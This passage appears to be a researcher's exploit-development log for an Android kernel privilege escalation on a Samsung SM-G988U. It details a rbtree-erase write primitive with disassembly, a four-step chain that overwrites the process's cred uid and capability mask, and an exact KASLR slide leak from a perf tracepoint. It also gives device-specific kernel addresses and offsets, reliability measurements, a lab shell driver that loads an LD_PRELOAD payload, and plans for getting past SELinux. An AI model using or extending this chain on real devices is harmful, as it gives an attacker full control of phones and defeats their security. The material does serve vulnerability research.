`x1`. With `rb_right == NULL` and `rb_left == T` (`+0x78`):

```
ldr  x10,[x0]        ; x10 = node->__rb_parent_color = q0
ands x9, x10, #~3    ; parent = q0 & ~3
str  x10,[rb_left]   ; W1: *(T) = q0
b.eq .parent_zero
ldr  x10,[parent,#0x10]  ; READ of q0+0x10
cmp  x10,x0
str  rb_left,[parent,#8] ; W2: *(q0+8) = T   (or *(q0+0x10) on match)
```

So `q0` must be readable at `+0x10` and writable at `+8`, exactly as the chain
assumes; `q0 == 0` takes `__rb_change_child` with a NULL parent and performs
only `*(T) = 0` (the zero write). Both `tree_entry` (`q0..q2`) and
`pi_tree_entry` (`q3..q5`) are erased with the same shape, so each fire does
the store twice to the same target.

### The chain: patch our own cred in place, four fires

The fake-cred plan in the `_text+0x4080000` page needed ~9 fires and forced
writes to `user_ns`/`security`/`user`/`group_info` (each a real pointer whose
`+8` also gets clobbered). Patching the *real* cred struct instead needs no
pointer replacement at all — refcounts, LSM blob, `user_ns` and `user` stay
untouched — and only four fires:

| fire | action |
| --- | --- |
| 0 | read `init_task.tasks.prev` -> newest task node; `task = node - 0x540` |
| 1 | read `task->cred` (`+0x7f8`) |
| 2 | zero write `cred+4` -> `uid = gid = 0` |
| 3 | write `CAPS_VALUE_VA` at `cred+0x38` -> `cap_effective = 0xffffffff` |

`GHOSTLOCK_VERIFY=1` inserts a `task->comm` read after fire 0 (five fires) and
rejects a wrong task instead of patching a stranger's cred.

After the chain the parent runs `setuid(0)` (rebuilds a clean cred from the
patched one; `cap_emulate_setxuid` keeps the mask because the new euid is 0)
and `setfsuid(0)` (capability check only, no LSM hook), then prints
`CapEff:` from `/proc/self/status` and writes `/data/local/tmp/rootproof`.

Fork shares the cred struct, so the child's cred — the one the newest task
carries — is the parent's cred: `getuid()` in the parent is the proof.

### Reliability

Four fires is exactly the run the previous session executed without a panic:
`GHOSTLOCK_MIRROR=<page>+slide` with indices 0..3 survived; index 4 faulted.
With p(single clean fire) ≈ 0.6 the four-fire chain lands ~13 % of boots
instead of ~1 % for the nine-fire fake cred.

Mirror pages remain the hard constraint: each fire leaves an rbtree in its
fake lock page, so a fresh page is needed every time and each page must be
zero at `+0x10`/`+0x18`/`+0x38`. The default base is now
`_text+0x4080000` (`0xffffff800c100000`), the page a device read confirmed
zero; the old `_text+0x3d80000` default read back
`0xffffffff00000000` and is wrong.

### What is still open

1. Verify the four pages `0xffffff800c100000 + 0x1000*idx`, idx 0..3, are
   zero on the boot in use (a read fire per page, or one read of idx 4 if a
   contiguous-zero assumption is good enough).
2. Device-confirm `uid=0` + `CapEff=00000000ffffffff` from the parent, and
   that `setfsuid(0)` returns 0.
3. SELinux: the process stays in the `shell` domain, so enforcing mode still
   denies privileged operations even with `CAP_SYS_ADMIN`. Full root needs a
   write to the policy/`selinux_state`, which is `__ro_after_init` in the
   image — i.e. the linear-map alias of the image page (the §6.5 vmemmap
   route), now reachable with the same `PAGE_OFFSET + phys` arithmetic the
   capability mask proved out.

## 2026-11-10 session: exact slide, the erase's real constraints, and the
## two hazards that were eating runs

Everything below is device-measured on the same SM-G988U unless marked.

### 1. Exact per-boot slide (replaces the 2 MB-grid oracle)

`tools/perf_leak.c`'s tracepoint id 21 sample IP is a *fixed* kernel text
return site on this build:

```
0xffffff800808c144: bl jopp_springboard_blr_x8
0xffffff800808c148: <-- sampled IP, inside syscall_trace_enter+0x114
```

so `slide = sample_ip - 0xffffff800808c148` exactly (4 KB granularity).
Integrated in `src/slide.c` as `slide_tp_anchor()`, tried first, with the
prefetch/perf sweeps left as fallbacks. The old 2 MB-grid oracle cannot
express the real slides (observed 0x10000, 0x58000, 0x108000, 0x1d8000 …)
and returned an impossible 0x200000 on a boot where the anchor proved
0xa0000.

Caveat measured this session: tracepoint perf access works instantly after
a reboot but *wedges* (open or workload hangs) after long uptime with many
panic/reboot cycles. A reboot restores it; the driver reboots when the
oracle stalls.

### 2. The erase's value constraints (from `rb_erase_cached` disasm)

`rb_erase_cached` @0xffffff800994b89c, with node = the stamped
`rt_mutex_waiter.tree_entry` and P = `__rb_parent_color`:

```
b914: ldr x10, [x0]          ; x10 = P          ("V" in src/slide.c)
b918: ands x9, x10, #~3      ; x9  = P & ~3     (rb parent)
b91c: str x10, [x8]          ; *(rb_left = T) = P        <- W1
b920: b.eq b9c4              ; P & ~3 == 0 ?
b924: ldr x10, [x9, #0x10]   ; read *(parent+0x10)
...
b930: str x8, [x9, #8]       ; *(parent+8) = T           <- W2
b9c4: str x8, [x1]           ; *root = T   (parent == 0 branch)
```

Two consequences that explain almost every store failure:

* **A small store value is unsafe.** With `P & ~3 == 0` the erase takes
  the `parent == 0` branch and writes `T` into the *tree root*. The same
  function erases `waiter->pi_tree_entry` from **the real task's**
  `pi_waiters` tree, so the root it corrupts is live kernel state - the
  next PI walk (`sched_setattr`, task exit, …) panics on it. Every fire
  that stored 0 or 1 (`task->cred`, `init_cred[0]`, `panic_on_oops`, …)
  died this way.
* **The store value must point at zeroed memory.** With a non-zero `P` the
  erase reads `*(P+0x10)` and the re-insert (`rb_insert_color_cached`)
  walks up from `rb_parent(node) = P & ~3`, dereferencing `*P` next. Real
  data there (e.g. `init_cred.usage == 4`) sends the walk to address 4 and
  faults. A zeroed `.bss` page (link `0xc100000`, offset +0x1ff) keeps
  both steps benign.

So the only store this primitive can make is **"write a mapped address"**,
and the useful target is `cap_effective`: the stored value's low 38 bits
*are* the caps mask. `0xffffff800c1001ff + slide` yields caps 0..8
(CHOWN, DAC_OVERRIDE, DAC_READ_SEARCH, FOWNER, FSETID, KILL, SETGID,
SETUID, SETPCAP) plus 20/26/27.

Corollary: the `init_cred` swap (`task->cred = &init_cred`, the obvious
one-store root) is **not reachable** with this primitive - `init_cred`'s
first qword is 4, and it cannot be made odd/zero without breaking the
refcount (which was itself a panic).

### 3. The chain runs; stores are what stay flaky

`GHOSTLOCK_CHAIN=1` performs, in the race child:

1. read `init_task.tasks.prev`      -> newest task node (our child thread)
2. read `task->cred` (0x7f8)        -> the cred struct
3. store `cap_effective` (0x38)     -> value = the zeroed-page address

Measured over ~30 boots: fire 1 succeeds ~75%, fire 2 ~70%, fire 3 much
rarer (0/4 in one batch). Each fire is one `sched_setattr` PI walk over the
dangling waiter; the doc's earlier note stands - the stamp is destroyed by
an EL0 IRQ that lands between the last `setsockopt` and the walk, roughly a
coin flip, and multi-fire chains multiply it. `GHOSTLOCK_SELF_FIRE=1`
(fire from the stamper's own thread) did not improve it here.

A phase-classification bug also hid real store failures for several
batches: `src/slide.c` only treated phases 3-4 as stores, so the newer
store phases were silently stamped as *reads of address 0*.

### 4. Two hazards that made results unreadable

* **`adb push` does not fsync.** Every run that panicked before f2fs
  checkpointed `/data/local/tmp/preload.so` reverted the payload to an
  older binary, so batches were silently testing stale builds. Always
  push, `adb shell sync`, then verify the md5 (`tools/deploy.sh` in the
  lab, mirrored below).
* **`perf_leak` needs a timeout.** With 200 iterations it can take minutes
  on a wedged device, and the driver hangs on it (no log, no progress).

### 5. Lab driver (as used this session)

```sh
# lab side, device serial R3CN806TKHR
deploy(){ adb push build/z3q-4.19.113/bin/preload.so /data/local/tmp/ \
          && adb shell sync; }
run(){    ip=$(timeout 30 adb shell /data/local/tmp/perf_leak 20 \
                 | grep '^IP id=21' | head -1 | sed 's/.*ip=//')
          sl=$(python3 -c "print('%x'%(0x$ip-0xffffff800808c148))")
          timeout 90 adb shell "cd /data/local/tmp && GHOSTLOCK_CHAIN=1 \
                 GHOSTLOCK_SLIDE=$sl LD_PRELOAD=/data/local/tmp/preload.so id"
          adb shell "grep -E 'CHAIN|CHILD' \$(ls -t /data/local/tmp/log_*.txt|head -1)"; }
```

### 6. What is still missing

A store that survives its own fire often enough to chain, or a
single-fire store that yields privilege. Current state: reads are solid,
the caps store's *value* and *target* are known-correct, and the remaining
loss is the per-fire stamp race. Ideas not yet tried: refresh the stamp
from a signal handler on the same CPU immediately before the fire;
use the `GHOSTLOCK_SELF_FIRE` path with the consumer reading only
afterwards; drop to two fires by reading `task->cred` and `cap_effective`
from a single 16-byte boot_id read (the readback serves two qwords) and
storing only once.
